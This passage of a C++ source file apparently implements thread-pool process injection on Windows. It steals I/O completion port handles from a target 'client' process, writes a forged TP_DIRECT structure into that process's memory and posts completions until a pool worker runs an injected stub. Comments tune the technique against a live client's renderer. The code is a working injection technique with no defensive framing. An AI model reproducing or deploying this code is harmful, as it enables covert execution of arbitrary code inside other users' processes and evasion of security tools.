      const HANDLE fresh = OpenProcess(PROCESS_DUP_HANDLE | PROCESS_QUERY_INFORMATION
         | PROCESS_VM_READ, FALSE, pid);
      if (fresh != nullptr) { collect(fresh, false); CloseHandle(fresh); reopened = true; }
   }

   std::printf("POOL direct handles=%zu idx=%d matches=%zu ports=%zu dup-err=%lu reopen=%u\n",
      count, ioTypeIndex, matches.size(), ports.size(),
      static_cast<unsigned long>(dupError), reopened ? 1U : 0U);
   std::fflush(stdout);
   if (ports.empty()) {
      set_stage2(ioTypeIndex < 0 ? "tp-no-type" : "tp-no-port",
         static_cast<long>(matches.size()), static_cast<long>(dupError));
      return false;
   }

   std::uint8_t direct[kTpDirectSize]{};
   std::memcpy(direct + kTpDirectCallback, &stub, sizeof(stub));
   // Win11's TP_DIRECT header, read off the target's own TP_IO (+0x00 = the
   // task's packed fields with the callbacks TAG set to 1 - "no finalizer" -
   // which the pool's deferred cleanup tests; a zero here is what it
   // dereferences ~5.9 s after a clean callback return on the bench and as a
   // frozen renderer on the live client, executing garbage|1), the ntdll
   // task-callbacks static at +0x08, and a self-pointed information list at
   // +0x28.  The static is shared ntdll memory, so its address is valid in
   // the target verbatim.
   const std::uint64_t taskTag = 1;
   std::memcpy(direct + 0x00, &taskTag, sizeof(taskTag));
   const std::uint64_t selfInfo = static_cast<std::uint64_t>(remotePage) + 0x28;
   (void)selfInfo;
   std::memcpy(direct + 0x28, &selfInfo, sizeof(selfInfo));   // IoCompletionInformationList.Flink
   std::memcpy(direct + 0x30, &selfInfo, sizeof(selfInfo));   // IoCompletionInformationList.Blink
   // The task-callbacks static: taken from this process's own ntdll, whose
   // data section sits at the same address in the target.
   {
      std::uint64_t callbacks = 0;
      if (local_callbacks_template(callbacks)) {
         std::memcpy(direct + 0x08, &callbacks, sizeof(callbacks));
         std::printf("POOL direct callbacks-template=0x%llx (ntdll static, +0x08)\n",
            static_cast<unsigned long long>(callbacks));
      } else {
         std::printf("POOL direct callbacks-template=none (planted zero)\n");
      }
      std::fflush(stdout);
   }
   SIZE_T written = 0;
   if (!WriteProcessMemory(process, reinterpret_cast<LPVOID>(static_cast<ULONG_PTR>(remotePage)),
          direct, sizeof(direct), &written)
      || written != sizeof(direct)) {
      for (HANDLE port : ports) CloseHandle(port);
      set_stage2("tp-write-failed", 0, 0);
      return false;
   }

   // A completion only runs if a pool worker is already waiting on that port, and
   // this client owns 23 of them, so posting is walked one port at a time.  The
   // caller's stub bumps a counter just past the TP_DIRECT before it does its work,
   // which is what tells a dispatched completion from a queued one; posting stops at
   // the first port that ran it instead of firing into every port in the client.
   const std::uint64_t markerAddress = remotePage + kTpDirectSize;
   std::uint32_t marker = 0;
   ReadProcessMemory(process, reinterpret_cast<LPCVOID>(static_cast<ULONG_PTR>(markerAddress)),
      &marker, sizeof(marker), nullptr);

   std::size_t posted = 0;
   std::size_t ran = 0;
   NTSTATUS lastStatus = 0;
   // A stub that does not bump the marker cannot report a dispatch, and a
   // completion delivered to a port this pool does not own runs our stub in a
   // component that never expected it.  One unproven post, then stop.
   constexpr std::size_t kMaxPostsWithoutEvidence = 1;
   for (HANDLE port : ports) {
      if (ran == 0 && posted >= kMaxPostsWithoutEvidence) break;
      const NTSTATUS status = setIo(port,
         reinterpret_cast<PVOID>(static_cast<ULONG_PTR>(remotePage)),
         reinterpret_cast<PVOID>(static_cast<ULONG_PTR>(argument)), 0, 0);
      if (status < 0) { lastStatus = status; continue; }
      ++posted;
      for (int wait = 0; wait < 8 && ran == 0; ++wait) {
         Sleep(25);
         std::uint32_t now = 0;
         if (ReadProcessMemory(process,
                reinterpret_cast<LPCVOID>(static_cast<ULONG_PTR>(markerAddress)),
                &now, sizeof(now), nullptr)
            && now != marker)
            ++ran;
      }
      if (ran != 0) break;
   }
   // Every duplicated port is closed once, including the ones the loop skipped.
   for (HANDLE port : ports) CloseHandle(port);
   std::printf("POOL direct posted=%zu ran=%zu marker=0x%x last=0x%lx\n", posted, ran,
      static_cast<unsigned>(marker), static_cast<unsigned long>(lastStatus));
   std::fflush(stdout);
   set_stage2(ran != 0 ? "tp-ran" : posted != 0 ? "tp-posted" : "tp-post-failed",
      static_cast<long>(posted), static_cast<long>(ran));
   return posted != 0 || ran != 0;
}

} // namespace prismshade::windows
